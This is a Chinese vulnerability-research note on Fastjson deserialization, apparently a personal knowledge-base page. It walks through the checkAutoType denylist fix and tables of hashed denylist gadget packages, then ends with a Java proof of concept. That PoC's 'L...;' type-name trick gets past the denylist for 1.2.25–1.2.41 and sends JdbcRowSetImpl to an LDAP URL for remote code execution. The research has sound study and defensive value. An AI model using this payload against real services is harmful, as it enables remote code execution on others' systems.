---
title: "FastJson 高版本Bypass"
slug: zp8v7bpnkf6cvvn2
doc_id: 264976652
category: "漏洞研究"
path: "漏洞研究 / 组件 / FastJason / Fastjson各版本绕过"
created: 2026-04-09 02:20
updated: 2026-06-13 03:00
words: 34502
yuque: https://www.yuque.com/jiangyueshi-xoot8/eptvim/zp8v7bpnkf6cvvn2
---
# 漏洞修复
我们首先来看一下Fastjson1.2.25 是怎么修复1.2.24版本的漏洞的

<font style="color:rgb(80, 80, 92);">修补方案就是将DefaultJSONParser.parseObject()函数中的</font>`<font style="color:rgb(83, 83, 96);">TypeUtils.loadClass</font>`<font style="color:rgb(80, 80, 92);">替换为checkAutoType()函数：</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775701970978-3fb48e5c-77f1-4f96-adc7-24c92513e4d4.png)

我们来看一下checkAutoType这个函数做了什么

```java
public Class<?> checkAutoType(String typeName, Class<?> expectClass) {
    if (typeName == null) {
        return null;
    }
 
    final String className = typeName.replace('$', '.');
 
    // autoTypeSupport默认为False
    // 当autoTypeSupport开启时，先白名单过滤，匹配成功即可加载该类，否则再黑名单过滤
    if (autoTypeSupport || expectClass != null) {
        for (int i = 0; i < acceptList.length; ++i) {
            String accept = acceptList[i];
            if (className.startsWith(accept)) {
                return TypeUtils.loadClass(typeName, defaultClassLoader);
            }
        }
 
        for (int i = 0; i < denyList.length; ++i) {
            String deny = denyList[i];
            if (className.startsWith(deny)) {
                throw new JSONException("autoType is not support. " + typeName);
            }
        }
    }
 
    // 从Map缓存中获取类，注意这是后面版本的漏洞点
    Class<?> clazz = TypeUtils.getClassFromMapping(typeName);
    if (clazz == null) {
        clazz = deserializers.findClass(typeName);
    }
 
    if (clazz != null) {
        if (expectClass != null && !expectClass.isAssignableFrom(clazz)) {
            throw new JSONException("type not match. " + typeName + " -> " + expectClass.getName());
        }
 
        return clazz;
    }
 
    // 当autoTypeSupport未开启时，先黑名单过滤，再白名单过滤，若白名单匹配上则直接加载该类，否则报错
    if (!autoTypeSupport) {
        for (int i = 0; i < denyList.length; ++i) {
            String deny = denyList[i];
            if (className.startsWith(deny)) {
                throw new JSONException("autoType is not support. " + typeName);
            }
        }
        for (int i = 0; i < acceptList.length; ++i) {
            String accept = acceptList[i];
            if (className.startsWith(accept)) {
                clazz = TypeUtils.loadClass(typeName, defaultClassLoader);
 
                if (expectClass != null && expectClass.isAssignableFrom(clazz)) {
                    throw new JSONException("type not match. " + typeName + " -> " + expectClass.getName());
                }
                return clazz;
            }
        }
    }
 
    if (autoTypeSupport || expectClass != null) {
        clazz = TypeUtils.loadClass(typeName, defaultClassLoader);
    }
 
    if (clazz != null) {
 
        if (ClassLoader.class.isAssignableFrom(clazz) // classloader is danger
            || DataSource.class.isAssignableFrom(clazz) // dataSource can load jdbc driver
           ) {
            throw new JSONException("autoType is not support. " + typeName);
        }
 
        if (expectClass != null) {
            if (expectClass.isAssignableFrom(clazz)) {
                return clazz;
            } else {
                throw new JSONException("type not match. " + typeName + " -> " + expectClass.getName());
            }
        }
    }
 
    if (!autoTypeSupport) {
        throw new JSONException("autoType is not support. " + typeName);
    }
 
    return clazz;
}
```

可以看到，主要是对@type的类进行了黑白名单的过滤

<font style="color:rgb(80, 80, 92);">acceptList为白名单（默认为空，可手动添加），denyList为黑名单（默认不为空）。</font><font style="color:rgb(80, 80, 92);">默认情况下，autoTypeSupport为False，即先进行黑名单过滤，遍历denyList，如果引入的库以denyList中某个deny开头，就会抛出异常，中断运行。</font>

<font style="color:rgb(80, 80, 92);">denyList黑名单中列出了常见的反序列化漏洞利用链Gadgets：</font>

```java
bsh
com.mchange
com.sun.
java.lang.Thread
java.net.Socket
java.rmi
javax.xml
org.apache.bcel
org.apache.commons.beanutils
org.apache.commons.collections.Transformer
org.apache.commons.collections.functors
org.apache.commons.collections4.comparators
org.apache.commons.fileupload
org.apache.myfaces.context.servlet
org.apache.tomcat
org.apache.wicket.util
org.codehaus.groovy.runtime
org.hibernate
org.jboss
org.mozilla.javascript
org.python.core
org.springframework
```

可以看到sun包和rmi都给过滤了

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775702387482-92339b3a-155e-4073-a8a3-7fdbb1186a5c.png)

运行报错，类型被过滤了

---

<font style="color:rgb(80, 80, 92);">autoTypeSupport是</font>`<font style="color:rgb(83, 83, 96);">checkAutoType()</font>`<font style="color:rgb(80, 80, 92);">函数出现后ParserConfig.java中新增的一个配置选项，在</font>`<font style="color:rgb(83, 83, 96);">checkAutoType()</font>`<font style="color:rgb(80, 80, 92);">函数的某些代码逻辑起到开关的作用。</font>

<font style="color:rgb(80, 80, 92);">默认情况下autoTypeSupport为False，将其设置为True有两种方法：</font>

+ <font style="color:rgb(80, 80, 92);">JVM启动参数：</font>`<font style="color:rgb(83, 83, 96);">-Dfastjson.parser.autoTypeSupport=true</font>`
+ <font style="color:rgb(80, 80, 92);">代码中设置：</font>`<font style="color:rgb(83, 83, 96);">ParserConfig.getGlobalInstance().setAutoTypeSupport(true);</font>`<font style="color:rgb(80, 80, 92);">，如果有使用非全局ParserConfig则用另外调用</font>`<font style="color:rgb(83, 83, 96);">setAutoTypeSupport(true);</font>`

<font style="color:rgb(80, 80, 92);">AutoType白名单设置方法：</font>

1. <font style="color:rgb(80, 80, 92);">JVM启动参数：</font>`<font style="color:rgb(83, 83, 96);">-Dfastjson.parser.autoTypeAccept=com.xx.a.,com.yy.</font>`
2. <font style="color:rgb(80, 80, 92);">代码中设置：</font>`<font style="color:rgb(83, 83, 96);">ParserConfig.getGlobalInstance().addAccept("com.xx.a");</font>`
3. <font style="color:rgb(80, 80, 92);">通过fastjson.properties文件配置。在1.2.25/1.2.26版本支持通过类路径的fastjson.properties文件来配置，配置方式如下：</font>`<font style="color:rgb(83, 83, 96);">fastjson.parser.autoTypeAccept=com.taobao.pac.client.sdk.dataobject.,com.cainiao.</font>`

<font style="color:rgb(83, 83, 96);"></font>

# <font style="color:rgb(83, 83, 96);">黑名单利用链</font>
<font style="color:rgb(80, 80, 92);">通过对黑名单的研究，我们可以找到具体版本有哪些利用链可以利用。</font>

<font style="color:rgb(80, 80, 92);">从1.2.42版本开始，Fastjson把原本明文形式的黑名单改成了哈希过的黑名单，目的就是为了防止安全研究者对其进行研究，提高漏洞利用门槛，但是有人已在Github上跑出了大部分黑名单包类：</font>[<font style="color:rgb(80, 80, 92);">https://github.com/LeadroyaL/fastjson-blacklist</font>](https://github.com/LeadroyaL/fastjson-blacklist)

<font style="color:rgb(80, 80, 92);">目前已知的哈希黑名单的对应表如下：</font>

| **<font style="color:rgb(80, 80, 92);">version</font>** | **<font style="color:rgb(80, 80, 92);">hash</font>** | **<font style="color:rgb(80, 80, 92);">hex-hash</font>** | **<font style="color:rgb(80, 80, 92);">name</font>** |
| --- | --- | --- | --- |
| <font style="color:rgb(80, 80, 92);">1.2.42</font> | <font style="color:rgb(80, 80, 92);">-8720046426850100497</font> | <font style="color:rgb(80, 80, 92);">0x86fc2bf9beaf7aefL</font> | <font style="color:rgb(80, 80, 92);">org.apache.commons.collections4.comparators</font> |
| <font style="color:rgb(80, 80, 92);">1.2.42</font> | <font style="color:rgb(80, 80, 92);">-8109300701639721088</font> | <font style="color:rgb(80, 80, 92);">0x8f75f9fa0df03f80L</font> | <font style="color:rgb(80, 80, 92);">org.python.core</font> |
| <font style="color:rgb(80, 80, 92);">1.2.42</font> | <font style="color:rgb(80, 80, 92);">-7966123100503199569</font> | <font style="color:rgb(80, 80, 92);">0x9172a53f157930afL</font> | <font style="color:rgb(80, 80, 92);">org.apache.tomcat</font> |
| <font style="color:rgb(80, 80, 92);">1.2.42</font> | <font style="color:rgb(80, 80, 92);">-7766605818834748097</font> | <font style="color:rgb(80, 80, 92);">0x9437792831df7d3fL</font> | <font style="color:rgb(80, 80, 92);">org.apache.xalan</font> |
| <font style="color:rgb(80, 80, 92);">1.2.42</font> | <font style="color:rgb(80, 80, 92);">-6835437086156813536</font> | <font style="color:rgb(80, 80, 92);">0xa123a62f93178b20L</font> | <font style="color:rgb(80, 80, 92);">javax.xml</font> |
| <font style="color:rgb(80, 80, 92);">1.2.42</font> | <font style="color:rgb(80, 80, 92);">-4837536971810737970</font> | <font style="color:rgb(80, 80, 92);">0xbcdd9dc12766f0ceL</font> | <font style="color:rgb(80, 80, 92);">org.springframework.</font> |
| <font style="color:rgb(80, 80, 92);">1.2.42</font> | <font style="color:rgb(80, 80, 92);">-4082057040235125754</font> | <font style="color:rgb(80, 80, 92);">0xc7599ebfe3e72406L</font> | <font style="color:rgb(80, 80, 92);">org.apache.commons.beanutils</font> |
| <font style="color:rgb(80, 80, 92);">1.2.42</font> | <font style="color:rgb(80, 80, 92);">-2364987994247679115</font> | <font style="color:rgb(80, 80, 92);">0xdf2ddff310cdb375L</font> | <font style="color:rgb(80, 80, 92);">org.apache.commons.collections.Transformer</font> |
| <font style="color:rgb(80, 80, 92);">1.2.42</font> | <font style="color:rgb(80, 80, 92);">-1872417015366588117</font> | <font style="color:rgb(80, 80, 92);">0xe603d6a51fad692bL</font> | <font style="color:rgb(80, 80, 92);">org.codehaus.groovy.runtime</font> |
| <font style="color:rgb(80, 80, 92);">1.2.42</font> | <font style="color:rgb(80, 80, 92);">-254670111376247151</font> | <font style="color:rgb(80, 80, 92);">0xfc773ae20c827691L</font> | <font style="color:rgb(80, 80, 92);">java.lang.Thread</font> |
| <font style="color:rgb(80, 80, 92);">1.2.42</font> | <font style="color:rgb(80, 80, 92);">-190281065685395680</font> | <font style="color:rgb(80, 80, 92);">0xfd5bfc610056d720L</font> | <font style="color:rgb(80, 80, 92);">javax.net.</font> |
| <font style="color:rgb(80, 80, 92);">1.2.42</font> | <font style="color:rgb(80, 80, 92);">313864100207897507</font> | <font style="color:rgb(80, 80, 92);">0x45b11bc78a3aba3L</font> | <font style="color:rgb(80, 80, 92);">com.mchange</font> |
| <font style="color:rgb(80, 80, 92);">1.2.42</font> | <font style="color:rgb(80, 80, 92);">1203232727967308606</font> | <font style="color:rgb(80, 80, 92);">0x10b2bdca849d9b3eL</font> | <font style="color:rgb(80, 80, 92);">org.apache.wicket.util</font> |
| <font style="color:rgb(80, 80, 92);">1.2.42</font> | <font style="color:rgb(80, 80, 92);">1502845958873959152</font> | <font style="color:rgb(80, 80, 92);">0x14db2e6fead04af0L</font> | <font style="color:rgb(80, 80, 92);">java.util.jar.</font> |
| <font style="color:rgb(80, 80, 92);">1.2.42</font> | <font style="color:rgb(80, 80, 92);">3547627781654598988</font> | <font style="color:rgb(80, 80, 92);">0x313bb4abd8d4554cL</font> | <font style="color:rgb(80, 80, 92);">org.mozilla.javascript</font> |
| <font style="color:rgb(80, 80, 92);">1.2.42</font> | <font style="color:rgb(80, 80, 92);">3730752432285826863</font> | <font style="color:rgb(80, 80, 92);">0x33c64b921f523f2fL</font> | <font style="color:rgb(80, 80, 92);">java.rmi</font> |
| <font style="color:rgb(80, 80, 92);">1.2.42</font> | <font style="color:rgb(80, 80, 92);">3794316665763266033</font> | <font style="color:rgb(80, 80, 92);">0x34a81ee78429fdf1L</font> | <font style="color:rgb(80, 80, 92);">java.util.prefs.</font> |
| <font style="color:rgb(80, 80, 92);">1.2.42</font> | <font style="color:rgb(80, 80, 92);">4147696707147271408</font> | <font style="color:rgb(80, 80, 92);">0x398f942e01920cf0L</font> | <font style="color:rgb(80, 80, 92);">com.sun.</font> |
| <font style="color:rgb(80, 80, 92);">1.2.42</font> | <font style="color:rgb(80, 80, 92);">5347909877633654828</font> | <font style="color:rgb(80, 80, 92);">0x4a3797b30328202cL</font> | <font style="color:rgb(80, 80, 92);">java.util.logging.</font> |
| <font style="color:rgb(80, 80, 92);">1.2.42</font> | <font style="color:rgb(80, 80, 92);">5450448828334921485</font> | <font style="color:rgb(80, 80, 92);">0x4ba3e254e758d70dL</font> | <font style="color:rgb(80, 80, 92);">org.apache.bcel</font> |
| <font style="color:rgb(80, 80, 92);">1.2.42</font> | <font style="color:rgb(80, 80, 92);">5751393439502795295</font> | <font style="color:rgb(80, 80, 92);">0x4fd10ddc6d13821fL</font> | <font style="color:rgb(80, 80, 92);">java.net.Socket</font> |
| <font style="color:rgb(80, 80, 92);">1.2.42</font> | <font style="color:rgb(80, 80, 92);">5944107969236155580</font> | <font style="color:rgb(80, 80, 92);">0x527db6b46ce3bcbcL</font> | <font style="color:rgb(80, 80, 92);">org.apache.commons.fileupload</font> |
| <font style="color:rgb(80, 80, 92);">1.2.42</font> | <font style="color:rgb(80, 80, 92);">6742705432718011780</font> | <font style="color:rgb(80, 80, 92);">0x5d92e6ddde40ed84L</font> | <font style="color:rgb(80, 80, 92);">org.jboss</font> |
| <font style="color:rgb(80, 80, 92);">1.2.42</font> | <font style="color:rgb(80, 80, 92);">7179336928365889465</font> | <font style="color:rgb(80, 80, 92);">0x63a220e60a17c7b9L</font> | <font style="color:rgb(80, 80, 92);">org.hibernate</font> |
| <font style="color:rgb(80, 80, 92);">1.2.42</font> | <font style="color:rgb(80, 80, 92);">7442624256860549330</font> | <font style="color:rgb(80, 80, 92);">0x6749835432e0f0d2L</font> | <font style="color:rgb(80, 80, 92);">org.apache.commons.collections.functors</font> |
| <font style="color:rgb(80, 80, 92);">1.2.42</font> | <font style="color:rgb(80, 80, 92);">8838294710098435315</font> | <font style="color:rgb(80, 80, 92);">0x7aa7ee3627a19cf3L</font> | <font style="color:rgb(80, 80, 92);">org.apache.myfaces.context.servlet</font> |
| <font style="color:rgb(80, 80, 92);">1.2.43</font> | <font style="color:rgb(80, 80, 92);">-2262244760619952081</font> | <font style="color:rgb(80, 80, 92);">0xe09ae4604842582fL</font> | <font style="color:rgb(80, 80, 92);">java.net.URL</font> |
| <font style="color:rgb(80, 80, 92);">1.2.46</font> | <font style="color:rgb(80, 80, 92);">-8165637398350707645</font> | <font style="color:rgb(80, 80, 92);">0x8eadd40cb2a94443L</font> | <font style="color:rgb(80, 80, 92);">junit.</font> |
| <font style="color:rgb(80, 80, 92);">1.2.46</font> | <font style="color:rgb(80, 80, 92);">-8083514888460375884</font> | <font style="color:rgb(80, 80, 92);">0x8fd1960988bce8b4L</font> | <font style="color:rgb(80, 80, 92);">org.apache.ibatis.datasource</font> |
| <font style="color:rgb(80, 80, 92);">1.2.46</font> | <font style="color:rgb(80, 80, 92);">-7921218830998286408</font> | <font style="color:rgb(80, 80, 92);">0x92122d710e364fb8L</font> | <font style="color:rgb(80, 80, 92);">org.osjava.sj.</font> |
| <font style="color:rgb(80, 80, 92);">1.2.46</font> | <font style="color:rgb(80, 80, 92);">-7768608037458185275</font> | <font style="color:rgb(80, 80, 92);">0x94305c26580f73c5L</font> | <font style="color:rgb(80, 80, 92);">org.apache.log4j.</font> |
| <font style="color:rgb(80, 80, 92);">1.2.46</font> | <font style="color:rgb(80, 80, 92);">-6179589609550493385</font> | <font style="color:rgb(80, 80, 92);">0xaa3daffdb10c4937L</font> | <font style="color:rgb(80, 80, 92);">org.logicalcobwebs.</font> |
| <font style="color:rgb(80, 80, 92);">1.2.46</font> | <font style="color:rgb(80, 80, 92);">-5194641081268104286</font> | <font style="color:rgb(80, 80, 92);">0xb7e8ed757f5d13a2L</font> | <font style="color:rgb(80, 80, 92);">org.apache.logging.</font> |
| <font style="color:rgb(80, 80, 92);">1.2.46</font> | <font style="color:rgb(80, 80, 92);">-3935185854875733362</font> | <font style="color:rgb(80, 80, 92);">0xc963695082fd728eL</font> | <font style="color:rgb(80, 80, 92);">org.apache.commons.dbcp</font> |
| <font style="color:rgb(80, 80, 92);">1.2.46</font> | <font style="color:rgb(80, 80, 92);">-2753427844400776271</font> | <font style="color:rgb(80, 80, 92);">0xd9c9dbf6bbd27bb1L</font> | <font style="color:rgb(80, 80, 92);">com.ibatis.sqlmap.engine.datasource</font> |
| <font style="color:rgb(80, 80, 92);">1.2.46</font> | <font style="color:rgb(80, 80, 92);">-1589194880214235129</font> | <font style="color:rgb(80, 80, 92);">0xe9f20bad25f60807L</font> | <font style="color:rgb(80, 80, 92);">org.jdom.</font> |
| <font style="color:rgb(80, 80, 92);">1.2.46</font> | <font style="color:rgb(80, 80, 92);">1073634739308289776</font> | <font style="color:rgb(80, 80, 92);">0xee6511b66fd5ef0L</font> | <font style="color:rgb(80, 80, 92);">org.slf4j.</font> |
| <font style="color:rgb(80, 80, 92);">1.2.46</font> | <font style="color:rgb(80, 80, 92);">5688200883751798389</font> | <font style="color:rgb(80, 80, 92);">0x4ef08c90ff16c675L</font> | <font style="color:rgb(80, 80, 92);">javassist.</font> |
| <font style="color:rgb(80, 80, 92);">1.2.46</font> | <font style="color:rgb(80, 80, 92);">7017492163108594270</font> | <font style="color:rgb(80, 80, 92);">0x616323f12c2ce25eL</font> | <font style="color:rgb(80, 80, 92);">oracle.net</font> |
| <font style="color:rgb(80, 80, 92);">1.2.46</font> | <font style="color:rgb(80, 80, 92);">8389032537095247355</font> | <font style="color:rgb(80, 80, 92);">0x746bd4a53ec195fbL</font> | <font style="color:rgb(80, 80, 92);">org.jaxen.</font> |
| <font style="color:rgb(80, 80, 92);">1.2.48</font> | <font style="color:rgb(80, 80, 92);">1459860845934817624</font> | <font style="color:rgb(80, 80, 92);">0x144277b467723158L</font> | <font style="color:rgb(80, 80, 92);">java.net.InetAddress</font> |
| <font style="color:rgb(80, 80, 92);">1.2.48</font> | <font style="color:rgb(80, 80, 92);">8409640769019589119</font> | <font style="color:rgb(80, 80, 92);">0x74b50bb9260e31ffL</font> | <font style="color:rgb(80, 80, 92);">java.lang.Class</font> |
| <font style="color:rgb(80, 80, 92);">1.2.49</font> | <font style="color:rgb(80, 80, 92);">4904007817188630457</font> | <font style="color:rgb(80, 80, 92);">0x440e89208f445fb9L</font> | <font style="color:rgb(80, 80, 92);">com.alibaba.fastjson.annotation</font> |
| <font style="color:rgb(80, 80, 92);">1.2.59</font> | <font style="color:rgb(80, 80, 92);">5100336081510080343</font> | <font style="color:rgb(80, 80, 92);">0x46c808a4b5841f57L</font> | <font style="color:rgb(80, 80, 92);">org.apache.cxf.jaxrs.provider.</font> |
| <font style="color:rgb(80, 80, 92);">1.2.59</font> | <font style="color:rgb(80, 80, 92);">6456855723474196908</font> | <font style="color:rgb(80, 80, 92);">0x599b5c1213a099acL</font> | <font style="color:rgb(80, 80, 92);">ch.qos.logback.</font> |
| <font style="color:rgb(80, 80, 92);">1.2.59</font> | <font style="color:rgb(80, 80, 92);">8537233257283452655</font> | <font style="color:rgb(80, 80, 92);">0x767a586a5107feefL</font> | <font style="color:rgb(80, 80, 92);">net.sf.ehcache.transaction.manager.</font> |
| <font style="color:rgb(80, 80, 92);">1.2.60</font> | <font style="color:rgb(80, 80, 92);">3688179072722109200</font> | <font style="color:rgb(80, 80, 92);">0x332f0b5369a18310L</font> | <font style="color:rgb(80, 80, 92);">com.zaxxer.hikari.</font> |
| <font style="color:rgb(80, 80, 92);">1.2.61</font> | <font style="color:rgb(80, 80, 92);">-4401390804044377335</font> | <font style="color:rgb(80, 80, 92);">0xc2eb1e621f439309L</font> | <font style="color:rgb(80, 80, 92);">flex.messaging.util.concurrent.AsynchBeansWorkManagerExecutor</font> |
| <font style="color:rgb(80, 80, 92);">1.2.61</font> | <font style="color:rgb(80, 80, 92);">-1650485814983027158</font> | <font style="color:rgb(80, 80, 92);">0xe9184be55b1d962aL</font> | <font style="color:rgb(80, 80, 92);">org.apache.openjpa.ee.</font> |
| <font style="color:rgb(80, 80, 92);">1.2.61</font> | <font style="color:rgb(80, 80, 92);">-1251419154176620831</font> | <font style="color:rgb(80, 80, 92);">0xeea210e8da2ec6e1L</font> | <font style="color:rgb(80, 80, 92);">oracle.jdbc.rowset.OracleJDBCRowSet</font> |
| <font style="color:rgb(80, 80, 92);">1.2.61</font> | <font style="color:rgb(80, 80, 92);">-9822483067882491</font> | <font style="color:rgb(80, 80, 92);">0xffdd1a80f1ed3405L</font> | <font style="color:rgb(80, 80, 92);">com.mysql.cj.jdbc.admin.</font> |
| <font style="color:rgb(80, 80, 92);">1.2.61</font> | <font style="color:rgb(80, 80, 92);">99147092142056280</font> | <font style="color:rgb(80, 80, 92);">0x1603dc147a3e358L</font> | <font style="color:rgb(80, 80, 92);">oracle.jdbc.connector.OracleManagedConnectionFactory</font> |
| <font style="color:rgb(80, 80, 92);">1.2.61</font> | <font style="color:rgb(80, 80, 92);">3114862868117605599</font> | <font style="color:rgb(80, 80, 92);">0x2b3a37467a344cdfL</font> | <font style="color:rgb(80, 80, 92);">org.apache.ibatis.parsing.</font> |
| <font style="color:rgb(80, 80, 92);">1.2.61</font> | <font style="color:rgb(80, 80, 92);">4814658433570175913</font> | <font style="color:rgb(80, 80, 92);">0x42d11a560fc9fba9L</font> | <font style="color:rgb(80, 80, 92);">org.apache.axis2.jaxws.spi.handler.</font> |
| <font style="color:rgb(80, 80, 92);">1.2.61</font> | <font style="color:rgb(80, 80, 92);">6511035576063254270</font> | <font style="color:rgb(80, 80, 92);">0x5a5bd85c072e5efeL</font> | <font style="color:rgb(80, 80, 92);">jodd.db.connection.</font> |
| <font style="color:rgb(80, 80, 92);">1.2.61</font> | <font style="color:rgb(80, 80, 92);">8925522461579647174</font> | <font style="color:rgb(80, 80, 92);">0x7bddd363ad3998c6L</font> | <font style="color:rgb(80, 80, 92);">org.apache.commons.configuration.JNDIConfiguration</font> |
| <font style="color:rgb(80, 80, 92);">1.2.62</font> | <font style="color:rgb(80, 80, 92);">-9164606388214699518</font> | <font style="color:rgb(80, 80, 92);">0x80d0c70bcc2fea02L</font> | <font style="color:rgb(80, 80, 92);">org.apache.ibatis.executor.</font> |
| <font style="color:rgb(80, 80, 92);">1.2.62</font> | <font style="color:rgb(80, 80, 92);">-8649961213709896794</font> | <font style="color:rgb(80, 80, 92);">0x87f52a1b07ea33a6L</font> | <font style="color:rgb(80, 80, 92);">net.sf.cglib.</font> |
| <font style="color:rgb(80, 80, 92);">1.2.62</font> | <font style="color:rgb(80, 80, 92);">-5764804792063216819</font> | <font style="color:rgb(80, 80, 92);">0xafff4c95b99a334dL</font> | <font style="color:rgb(80, 80, 92);">com.mysql.cj.jdbc.MysqlDataSource</font> |
| <font style="color:rgb(80, 80, 92);">1.2.62</font> | <font style="color:rgb(80, 80, 92);">-4438775680185074100</font> | <font style="color:rgb(80, 80, 92);">0xc2664d0958ecfe4cL</font> | <font style="color:rgb(80, 80, 92);">aj.org.objectweb.asm.</font> |
| <font style="color:rgb(80, 80, 92);">1.2.62</font> | <font style="color:rgb(80, 80, 92);">-3319207949486691020</font> | <font style="color:rgb(80, 80, 92);">0xd1efcdf4b3316d34L</font> | <font style="color:rgb(80, 80, 92);">oracle.jdbc.</font> |
| <font style="color:rgb(80, 80, 92);">1.2.62</font> | <font style="color:rgb(80, 80, 92);">-2192804397019347313</font> | <font style="color:rgb(80, 80, 92);">0xe1919804d5bf468fL</font> | <font style="color:rgb(80, 80, 92);">org.apache.commons.collections.comparators.</font> |
| <font style="color:rgb(80, 80, 92);">1.2.62</font> | <font style="color:rgb(80, 80, 92);">-2095516571388852610</font> | <font style="color:rgb(80, 80, 92);">0xe2eb3ac7e56c467eL</font> | <font style="color:rgb(80, 80, 92);">net.sf.ehcache.hibernate.</font> |
| <font style="color:rgb(80, 80, 92);">1.2.62</font> | <font style="color:rgb(80, 80, 92);">4750336058574309</font> | <font style="color:rgb(80, 80, 92);">0x10e067cd55c5e5L</font> | <font style="color:rgb(80, 80, 92);">com.mysql.cj.log.</font> |
| <font style="color:rgb(80, 80, 92);">1.2.62</font> | <font style="color:rgb(80, 80, 92);">218512992947536312</font> | <font style="color:rgb(80, 80, 92);">0x3085068cb7201b8L</font> | <font style="color:rgb(80, 80, 92);">org.h2.jdbcx.</font> |
| <font style="color:rgb(80, 80, 92);">1.2.62</font> | <font style="color:rgb(80, 80, 92);">823641066473609950</font> | <font style="color:rgb(80, 80, 92);">0xb6e292fa5955adeL</font> | <font style="color:rgb(80, 80, 92);">org.apache.commons.logging.</font> |
| <font style="color:rgb(80, 80, 92);">1.2.62</font> | <font style="color:rgb(80, 80, 92);">1534439610567445754</font> | <font style="color:rgb(80, 80, 92);">0x154b6cb22d294cfaL</font> | <font style="color:rgb(80, 80, 92);">org.apache.ibatis.reflection.</font> |
| <font style="color:rgb(80, 80, 92);">1.2.62</font> | <font style="color:rgb(80, 80, 92);">1818089308493370394</font> | <font style="color:rgb(80, 80, 92);">0x193b2697eaaed41aL</font> | <font style="color:rgb(80, 80, 92);">org.h2.server.</font> |
| <font style="color:rgb(80, 80, 92);">1.2.62</font> | <font style="color:rgb(80, 80, 92);">2164696723069287854</font> | <font style="color:rgb(80, 80, 92);">0x1e0a8c3358ff3daeL</font> | <font style="color:rgb(80, 80, 92);">org.apache.ibatis.datasource.</font> |
| <font style="color:rgb(80, 80, 92);">1.2.62</font> | <font style="color:rgb(80, 80, 92);">2653453629929770569</font> | <font style="color:rgb(80, 80, 92);">0x24d2f6048fef4e49L</font> | <font style="color:rgb(80, 80, 92);">org.objectweb.asm.</font> |
| <font style="color:rgb(80, 80, 92);">1.2.62</font> | <font style="color:rgb(80, 80, 92);">2836431254737891113</font> | <font style="color:rgb(80, 80, 92);">0x275d0732b877af29L</font> | <font style="color:rgb(80, 80, 92);">flex.messaging.util.concurrent.</font> |
| <font style="color:rgb(80, 80, 92);">1.2.62</font> | <font style="color:rgb(80, 80, 92);">3089451460101527857</font> | <font style="color:rgb(80, 80, 92);">0x2adfefbbfe29d931L</font> | <font style="color:rgb(80, 80, 92);">org.apache.ibatis.javassist.</font> |
| <font style="color:rgb(80, 80, 92);">1.2.62</font> | <font style="color:rgb(80, 80, 92);">3718352661124136681</font> | <font style="color:rgb(80, 80, 92);">0x339a3e0b6beebee9L</font> | <font style="color:rgb(80, 80, 92);">org.apache.ibatis.ognl.</font> |
| <font style="color:rgb(80, 80, 92);">1.2.62</font> | <font style="color:rgb(80, 80, 92);">4046190361520671643</font> | <font style="color:rgb(80, 80, 92);">0x3826f4b2380c8b9bL</font> | <font style="color:rgb(80, 80, 92);">com.mysql.cj.jdbc.MysqlConnectionPoolDataSource</font> |
| <font style="color:rgb(80, 80, 92);">1.2.62</font> | <font style="color:rgb(80, 80, 92);">6280357960959217660</font> | <font style="color:rgb(80, 80, 92);">0x5728504a6d454ffcL</font> | <font style="color:rgb(80, 80, 92);">org.apache.ibatis.scripting.</font> |
| <font style="color:rgb(80, 80, 92);">1.2.62</font> | <font style="color:rgb(80, 80, 92);">6734240326434096246</font> | <font style="color:rgb(80, 80, 92);">0x5d74d3e5b9370476L</font> | <font style="color:rgb(80, 80, 92);">com.mysql.cj.jdbc.MysqlXADataSource</font> |
| <font style="color:rgb(80, 80, 92);">1.2.62</font> | <font style="color:rgb(80, 80, 92);">7123326897294507060</font> | <font style="color:rgb(80, 80, 92);">0x62db241274397c34L</font> | <font style="color:rgb(80, 80, 92);">org.apache.commons.collections.functors.</font> |
| <font style="color:rgb(80, 80, 92);">1.2.62</font> | <font style="color:rgb(80, 80, 92);">8488266005336625107</font> | <font style="color:rgb(80, 80, 92);">0x75cc60f5871d0fd3L</font> | <font style="color:rgb(80, 80, 92);">org.apache.commons.configuration</font> |


<font style="color:rgb(80, 80, 92);">目前未知的哈希黑名单：</font>

| **<font style="color:rgb(80, 80, 92);">version</font>** | **<font style="color:rgb(80, 80, 92);">hash</font>** | **<font style="color:rgb(80, 80, 92);">hex-hash</font>** | **<font style="color:rgb(80, 80, 92);">name</font>** |
| --- | --- | --- | --- |
| <font style="color:rgb(80, 80, 92);">1.2.42</font> | <font style="color:rgb(80, 80, 92);">33238344207745342</font> | <font style="color:rgb(80, 80, 92);">0x761619136cc13eL</font> | |
| <font style="color:rgb(80, 80, 92);">1.2.62</font> | <font style="color:rgb(80, 80, 92);">-6316154655839304624</font> | <font style="color:rgb(80, 80, 92);">0xa85882ce1044c450L</font> | |
| <font style="color:rgb(80, 80, 92);">1.2.62</font> | <font style="color:rgb(80, 80, 92);">-5472097725414717105</font> | <font style="color:rgb(80, 80, 92);">0xb40f341c746ec94fL</font> | |
| <font style="color:rgb(80, 80, 92);">1.2.62</font> | <font style="color:rgb(80, 80, 92);">-4608341446948126581</font> | <font style="color:rgb(80, 80, 92);">0xc00be1debaf2808bL</font> | |
| <font style="color:rgb(80, 80, 92);">1.2.62</font> | <font style="color:rgb(80, 80, 92);">3256258368248066264</font> | <font style="color:rgb(80, 80, 92);">0x2d308dbbc851b0d8L</font> | |
| <font style="color:rgb(80, 80, 92);">1.2.62</font> | <font style="color:rgb(80, 80, 92);">4841947709850912914</font> | <font style="color:rgb(80, 80, 92);">0x43320dc9d2ae0892L</font> | |
| <font style="color:rgb(80, 80, 92);">1.2.62</font> | <font style="color:rgb(80, 80, 92);">6534946468240507089</font> | <font style="color:rgb(80, 80, 92);">0x5ab0cb3071ab40d1L</font> | |


  
 

# Bypass方式
## 1.2.25 - 1.2.41
这种方式很简单，既然JdbcRowSetImpl被过滤了，那么在包名前面加一个L，结尾加一个;来绕过

此方法需要开启AutoTypeSupport

```java
package moon5.fun.bypass;

import com.alibaba.fastjson.JSON;
import com.alibaba.fastjson.parser.ParserConfig;

public class BypassExp1 {
    public static void main(String[] args) {
        ParserConfig.getGlobalInstance().setAutoTypeSupport(true);
        String payload = "{\"@type\":\"Lcom.sun.rowset.JdbcRowSetImpl;\",\"dataSourceName\":\"ldap://localhost:1099/Rce\", \"autoCommit\":true}";
        JSON.parse(payload);
    }
}

```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775732566049-8de75dc6-145e-4242-851f-13bf995c19c7.png)

---

我们来调试分析一下为什么加上L和;就可以绕过了

